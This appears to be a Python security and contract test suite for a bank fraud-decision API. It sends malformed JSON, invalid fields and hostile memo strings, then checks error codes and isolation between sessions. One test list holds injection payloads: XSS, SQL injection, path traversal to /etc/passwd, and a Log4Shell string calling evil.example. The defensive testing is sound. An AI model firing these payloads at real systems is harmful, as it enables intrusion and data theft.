"""Validation fuzz + contract schema + session isolation
(api_security_fuzzing + api_contract_testing).

Every case asserts the exact documented error code, that no 500 or stack
trace ever appears, and that an invalid event changes no state (a valid event
with the same seq still takes its turn). Hostile strings are data, never
instructions. Session isolation is tested as access control.

Usage: python test_fuzz.py [base_url]   (default http://127.0.0.1:8000)
The server must already be running (uvicorn main:app --workers 1).
"""
import json
import sys
import time
import urllib.error
import urllib.request
from datetime import datetime, timedelta

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8000"
RUN = str(int(time.time()))[-6:]
fails = []


def check(label, cond, detail=""):
    if cond:
        print(f"PASS {label}")
    else:
        fails.append(f"{label}: {detail}")
        print(f"FAIL {label}: {detail}")


def post_raw(data, headers=None):
    h = {"Content-Type": "application/json"}
    if headers:
        h.update(headers)
    req = urllib.request.Request(BASE + "/decide", data=data, headers=h, method="POST")
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            return r.status, json.loads(r.read().decode()), r.headers.get("Content-Type")
    except urllib.error.HTTPError as e:
        return e.code, json.loads(e.read().decode()), e.headers.get("Content-Type")
    except Exception as e:
        return None, {"crash": repr(e)}, None


def post(ev):
    return post_raw(json.dumps(ev).encode())


def T(mins):
    return (datetime(2026, 12, 10, 22, 0, 0) + timedelta(minutes=mins)).strftime(
        "%Y-%m-%dT%H:%M:%S+06:00")


def cust():
    return {"id": "C-1", "segment": "SALARIED", "age_band": "26-35",
            "avg_monthly_out": 30000, "home_geo": "Dhaka",
            "account_age_days": 1460, "last_active_days": 1}


def env(sid, seq, typ, mins, **kw):
    e = {"session_id": sid, "seq": seq, "type": typ, "ts": T(mins),
         "received_at": T(mins)}
    e.update(kw)
    return e


def transfer(sid, seq, mins, amount, **kw):
    e = env(sid, seq, "TRANSFER", mins, customer=cust(), account_id="A-1",
            amount=amount, rail="NPSB", device_id="D-1", geo="Dhaka",
            counterparty={"account_id": "X-1", "bank": "Eastern Bank",
                          "name": "Rakib Traders", "first_seen": None})
    e.update(kw)
    return e


def start(sid, rules=None, balance=100000):
    if rules is None:
        rules = []
    cfg = {"night_start": T(0), "night_end": T(300),
           "hold_capacity_per_hour": 5, "gap_timeout_ms": 1500,
           "accounts": [{"account_id": "A-1", "customer_id": "C-1",
                         "balance": balance},
                        {"account_id": "A-2", "customer_id": "C-1",
                         "balance": 50000}],
           "rules": {"version": "R-1", "default": {"decision": "APPROVE",
                                                    "reason": "NONE"}, "rules": rules}}
    st, body, _ = post(env(sid, 1, "SESSION_START", 0, config=cfg))
    assert st == 200, f"start failed: {st} {body}"
    return sid


def expect_error(label, got, status, code):
    st, body, ct = got
    ok = (st == status and body == {"error": code}
          and isinstance(ct, str) and "application/json" in ct)
    check(label, ok, f"got status={st} body={body} content-type={ct}")


def expect_no_state_change(label, sid, seq, valid_event):
    """After an invalid event, the same seq must still take its turn."""
    st, body, _ = post(valid_event)
    ok = st == 200 and body.get("decision") in ("APPROVE", "HOLD", "DECLINE")
    check(label, ok, f"got status={st} body={body}")


# ---------------------------------------------------------------- malformed bodies
def malformed():
    cases = [
        ("empty body", b""),
        ("lone brace", b"{"),
        ("array body", b"[1, 2]"),
        ("bare number", b"42"),
        ("bare string", b'"hello"'),
        ("bare null", b"null"),
        ("bare true", b"true"),
        ("trailing junk", b'{"a": 1} xyz'),
        ("single quotes", b"{'a': 1}"),
        ("unquoted keys", b"{a: 1}"),
        ("null byte inside", b'{"a": "x\x00y"}'),
        ("1MB of junk", b"x" * 1_000_000),
    ]
    for label, data in cases:
        expect_error(f"malformed {label}", post_raw(data), 400, "MALFORMED_JSON")
    # 2000-deep nesting is VALID JSON in this Python's C scanner, so it
    # parses to a dict without envelope fields -> MISSING_FIELD (spec SS8.4:
    # malformed JSON is MALFORMED_JSON; this body is not malformed).
    # 10000-deep nesting does exceed the parser's recursion limit and is
    # rejected as MALFORMED_JSON. Neither may crash the server.
    expect_error("malformed 2000-deep nesting valid JSON missing fields",
                 post_raw((b'{"a":' * 2000 + b'"x"' + b'}' * 2000)),
                 400, "MISSING_FIELD")
    expect_error("malformed 10000-deep nesting exceeds parser recursion",
                 post_raw((b'{"a":' * 10000 + b'"x"' + b'}' * 10000)),
                 400, "MALFORMED_JSON")
    # BOM: the JSON parser strips it, so the body parses to a dict without
    # envelope fields, and fails as MISSING_FIELD rather than MALFORMED_JSON
    expect_error("malformed BOM prefix parses then MISSING_FIELD",
                 post_raw(b'\xef\xbb\xbf{"a": 1}'), 400, "MISSING_FIELD")


# ---------------------------------------------------------------- envelope validation
def envelope():
    sid = start(f"F-{RUN}-env")
    base = transfer(sid, 2, 0, 1000)
    for field in ("session_id", "seq", "type", "ts", "received_at"):
        e = dict(base)
        del e[field]
        expect_error(f"envelope missing {field}", post(e), 400, "MISSING_FIELD")
    for field in ("session_id", "seq", "type", "ts", "received_at"):
        e = dict(base)
        e[field] = None
        expect_error(f"envelope null {field}", post(e), 400, "MISSING_FIELD")
    bad = [
        ("seq string", {"seq": "2"}),
        ("seq float", {"seq": 2.5}),
        ("seq bool", {"seq": True}),
        ("seq zero", {"seq": 0}),
        ("seq negative", {"seq": -1}),
        ("session_id int", {"session_id": 123}),
        ("type int", {"type": 5}),
        ("ts words", {"ts": "yesterday"}),
        ("ts no tz", {"ts": "2026-12-10T22:00:00"}),
        ("ts bad month", {"ts": "2026-13-10T22:00:00+06:00"}),
        ("ts bad day", {"ts": "2026-12-32T22:00:00+06:00"}),
        ("received_at garbage", {"received_at": "not-a-time"}),
    ]
    for label, patch in bad:
        e = dict(base)
        e.update(patch)
        expect_error(f"envelope {label}", post(e), 400, "INVALID_FIELD")
    e = dict(base)
    e["type"] = "WIRE_TRANSFER"
    expect_error("envelope unknown type", post(e), 400, "UNKNOWN_TYPE")
    e = transfer(f"F-{RUN}-nosuch", 2, 0, 1000)
    expect_error("unknown session", post(e), 400, "UNKNOWN_SESSION")


# ---------------------------------------------------------------- field validation
def fields():
    sid = start(f"F-{RUN}-fld")
    seq = 2

    base = transfer(sid, seq, 0, 1000)
    e = dict(base)
    del e["amount"]
    expect_error("field missing amount", post(e), 400, "MISSING_FIELD")
    expect_no_state_change("field missing amount no turn taken", sid, seq,
                           transfer(sid, seq, 0, 1000))
    seq += 1
    for label, amount in (("zero", 0), ("negative", -5), ("float", 10.5),
                          ("string", "100"), ("bool", True), ("null", None)):
        e = transfer(sid, seq, 0, amount)
        if amount is None:
            expect_error(f"field amount {label}", post(e), 400, "MISSING_FIELD")
        else:
            expect_error(f"field amount {label}", post(e), 400, "INVALID_FIELD")
        seq += 1
    # a huge but valid positive integer is affordable, not invalid: it is a
    # well-formed amount the account cannot cover (spec SS8.4: amount must be
    # a positive whole number; SS10.2 step 3 declines it for funds).
    # Balance is 99000, not 100000: the no-state-change probe above debited
    # 1000 with a valid transfer at seq 2.
    st, body, _ = post(transfer(sid, seq, 0, 10 ** 30))
    check("field amount huge valid but unaffordable",
          st == 200 and body.get("decision") == "DECLINE"
          and body.get("reason_codes") == ["INSUFFICIENT_FUNDS"]
          and body.get("balance_after") == 99000,
          f"got status={st} body={body}")
    seq += 1
    for label, patch in (
            ("rail SWIFT", {"rail": "SWIFT"}),
            ("rail lowercase", {"rail": "npsb"}),
            ("entry_mode CHIP", None),
            ("segment VIP", None),
            ("success yes", None),
            ("verdict MAYBE", None),
            ("ref_seq zero", None),
            ("memo int", {"memo": 123}),
            ("device_id int", {"device_id": 7}),
            ("geo int", {"geo": 7}),
            ("account_id int", {"account_id": 7})):
        if patch is not None:
            e = transfer(sid, seq, 0, 1000)
            e.update(patch)
            expect_error(f"field {label}", post(e), 400, "INVALID_FIELD")
            seq += 1
    e = env(sid, seq, "CARD_TXN", 0, customer=cust(), account_id="A-1",
            amount=100, card_id="K-1",
            merchant={"id": "M-1", "category": "GROCERY", "country": "BD"},
            entry_mode="CHIP")
    expect_error("field entry_mode CHIP", post(e), 400, "INVALID_FIELD")
    seq += 1
    e = env(sid, seq, "LOGIN", 0, customer=dict(cust(), segment="VIP"),
            device_id="D-1", geo="Dhaka", success=True)
    expect_error("field segment VIP", post(e), 400, "INVALID_FIELD")
    seq += 1
    e = env(sid, seq, "LOGIN", 0, customer=cust(), device_id="D-1",
            geo="Dhaka", success="yes")
    expect_error("field success yes", post(e), 400, "INVALID_FIELD")
    seq += 1
    e = env(sid, seq, "ANALYST_VERDICT", 0, ref_seq=2, verdict="MAYBE")
    expect_error("field verdict MAYBE", post(e), 400, "INVALID_FIELD")
    seq += 1
    e = env(sid, seq, "ANALYST_VERDICT", 0, ref_seq=0, verdict="FRAUD")
    expect_error("field ref_seq zero", post(e), 400, "INVALID_FIELD")
    seq += 1
    e = transfer(sid, seq, 0, 1000)
    e["counterparty"] = {"account_id": "X-1", "bank": "B", "name": "N"}
    expect_error("field counterparty missing first_seen", post(e), 400,
                 "MISSING_FIELD")
    seq += 1
    e = transfer(sid, seq, 0, 1000)
    e["counterparty"]["first_seen"] = "10/10/2020"
    expect_error("field counterparty first_seen bad date", post(e), 400,
                 "INVALID_FIELD")
    seq += 1
    e = transfer(sid, seq, 0, 1000, account_id="A-999")
    expect_error("field unknown account", post(e), 400, "UNKNOWN_ACCOUNT")
    seq += 1
    e = transfer(sid, seq, 0, 1000, rail="INTERNAL")
    e["counterparty"]["account_id"] = "A-999"
    expect_error("field INTERNAL unknown receiver", post(e), 400, "UNKNOWN_ACCOUNT")
    seq += 1
    e = transfer(sid, seq, 0, 1000)
    e["customer"] = {"id": "C-1"}
    expect_error("field customer block incomplete", post(e), 400, "MISSING_FIELD")
    seq += 1
    e = transfer(sid, seq, 0, 1000)
    e["customer"]["avg_monthly_out"] = -1
    expect_error("field avg_monthly_out negative", post(e), 400, "INVALID_FIELD")


# ---------------------------------------------------------------- hostile strings
def hostile():
    memo_cases = [
        "<script>alert(1)</script>",
        "' OR '1'='1",
        "'; DROP TABLE accounts; --",
        "../../etc/passwd",
        "{{7*7}}",
        "${jndi:ldap://evil.example/x}",
        "%s %d %x",
        "bonus\u202e hidden",
        "a" * 100000,
        "INVEST BONUS \u200b",
    ]
    for i, memo in enumerate(memo_cases):
        sid = start(f"F-{RUN}-h{i}")
        st, body, _ = post(transfer(sid, 2, 0, 1000, memo=memo))
        ok = (st == 200 and body.get("decision") == "APPROVE"
              and body.get("balance_after") == 99000)
        check(f"hostile memo {i} processed as data", ok,
              f"got status={st} body={body}")
    # hostile memo still matches a contains_any rule, case-insensitively
    sid = start(f"F-{RUN}-hm", rules=[{
        "id": "R-M", "priority": 10, "enabled": True,
        "text": 'If the memo of the latest outgoing payment (transfer or MFS '
                'cash-out) from the same account contains any of these, ignoring '
                'case: "bonus", then hold it for the analysts as card testing, and '
                "keep checking the rest."}])
    post(transfer(sid, 2, 0, 1000, memo="seed"))
    st, body, _ = post(transfer(sid, 3, 5, 1000, memo="nothing"))
    ok = (st == 200 and body.get("decision") == "APPROVE"
          and body.get("facts", {}).get("f.last_out_memo") == "seed")
    check("hostile memo rule reads plain text", ok, f"got {st} {body}")
    # The rule reads f.last_out_memo, the PREVIOUS outgoing payment's memo
    # (SS2), not the current event's memo: the hostile memo must be the
    # previous event's memo for the rule to match it.
    post(transfer(sid, 4, 10, 1000, memo="<b>BONUS</b>"))
    st, body, _ = post(transfer(sid, 5, 15, 1000, memo="nothing"))
    ok = (st == 200 and body.get("decision") == "HOLD"
          and body.get("matched_rules") == ["R-M"])
    check("hostile memo contains bonus matches rule", ok, f"got {st} {body}")


# ---------------------------------------------------------------- contract schema
def contract():
    import urllib.request as u
    with u.urlopen(BASE + "/health", timeout=10) as r:
        check("health exact body", r.status == 200
              and json.loads(r.read().decode()) == {"status": "ok"}
              and "application/json" in r.headers.get("Content-Type", ""),
              f"got {r.status}")
    sid = start(f"F-{RUN}-ct")
    st, body, ct = post(transfer(sid, 2, 0, 1000))
    want_keys = {"decision", "reason_codes", "matched_rules", "actions",
                 "balance_after", "facts", "explanation"}
    check("contract money APPROVE exact keys", set(body) == want_keys,
          f"got keys {sorted(body)}")
    check("contract money APPROVE types",
          isinstance(body.get("decision"), str)
          and isinstance(body.get("reason_codes"), list)
          and isinstance(body.get("matched_rules"), list)
          and isinstance(body.get("actions"), list)
          and isinstance(body.get("balance_after"), int)
          and not isinstance(body.get("balance_after"), bool)
          and isinstance(body.get("facts"), dict)
          and isinstance(body.get("explanation"), str)
          and body.get("explanation") != "",
          f"got {body}")
    check("contract content-type json", isinstance(ct, str)
          and "application/json" in ct, f"got {ct}")
    st, body, _ = post(env(sid, 3, "LOGIN", 5, customer=cust(), device_id="D-1",
                           geo="Dhaka", success=True))
    check("contract ACK exact keys",
          body == {"decision": "ACK", "reason_codes": ["NONE"],
                   "matched_rules": [], "actions": []}, f"got {body}")
    st, body, _ = post(transfer(sid, 4, 10, 1000, account_id="A-999"))
    check("contract error exact keys", body == {"error": "UNKNOWN_ACCOUNT"},
          f"got {body}")


# ---------------------------------------------------------------- session isolation
def isolation():
    rule = {"id": "R-FRZ", "priority": 10, "enabled": True,
            "text": "If the amount is 1000 Taka or more, then decline it as mule "
                    "activity, freeze the account, and don't check any further rules."}
    sid_x = start(f"F-{RUN}-ix", rules=[rule])
    # Y has NO rules: its transfer must APPROVE unless X's freeze leaked
    sid_y = start(f"F-{RUN}-iy", rules=[])
    st, body, _ = post(transfer(sid_x, 2, 0, 1000))
    check("isolation X frozen", body.get("decision") == "DECLINE"
          and body.get("actions") == [{"type": "FREEZE", "account_id": "A-1"}],
          f"got {body}")
    st, body, _ = post(transfer(sid_y, 2, 0, 1000))
    check("isolation Y not frozen by X",
          body.get("decision") == "APPROVE"
          and body.get("balance_after") == 99000, f"got {body}")
    # hold in X must not reserve in Y
    sid_x2 = start(f"F-{RUN}-ix2", rules=[{
        "id": "R-H", "priority": 10, "enabled": True,
        "text": "If the amount is 1000 Taka or more, then hold it for the analysts "
                "as card testing, and keep checking the rest."}])
    sid_y2 = start(f"F-{RUN}-iy2", rules=[])
    post(transfer(sid_x2, 2, 0, 50000))
    st, body, _ = post(transfer(sid_y2, 2, 0, 50000))
    check("isolation Y balance ignores X hold",
          body.get("decision") == "APPROVE" and body.get("balance_after") == 50000,
          f"got {body}")
    # confirmed fraud in X must not mark the payee in Y
    crule = {"id": "R-CF", "priority": 10, "enabled": True,
             "text": "If the payee has been confirmed as a fraudster, then decline "
                     "it as mule activity, and keep checking the rest."}
    sid_x3 = start(f"F-{RUN}-ix3", rules=[crule])
    sid_y3 = start(f"F-{RUN}-iy3", rules=[crule])
    post(transfer(sid_x3, 2, 0, 1000))
    st, body, _ = post(env(sid_x3, 3, "ANALYST_VERDICT", 5, ref_seq=2,
                           verdict="FRAUD"))
    check("isolation X verdict ACK", body.get("decision") == "ACK", f"got {body}")
    st, body, _ = post(transfer(sid_x3, 4, 10, 1000))
    check("isolation X payee confirmed fraud",
          body.get("decision") == "DECLINE"
          and body.get("matched_rules") == ["R-CF"], f"got {body}")
    st, body, _ = post(transfer(sid_y3, 2, 0, 1000))
    check("isolation Y payee not confirmed",
          body.get("decision") == "APPROVE", f"got {body}")


def main():
    for fn in (malformed, envelope, fields, hostile, contract, isolation):
        try:
            fn()
        except Exception:
            import traceback
            traceback.print_exc()
            fails.append(f"{fn.__name__} crashed")
    print()
    print("FAILURES:", fails if fails else "none")
    return 1 if fails else 0


if __name__ == "__main__":
    sys.exit(main())
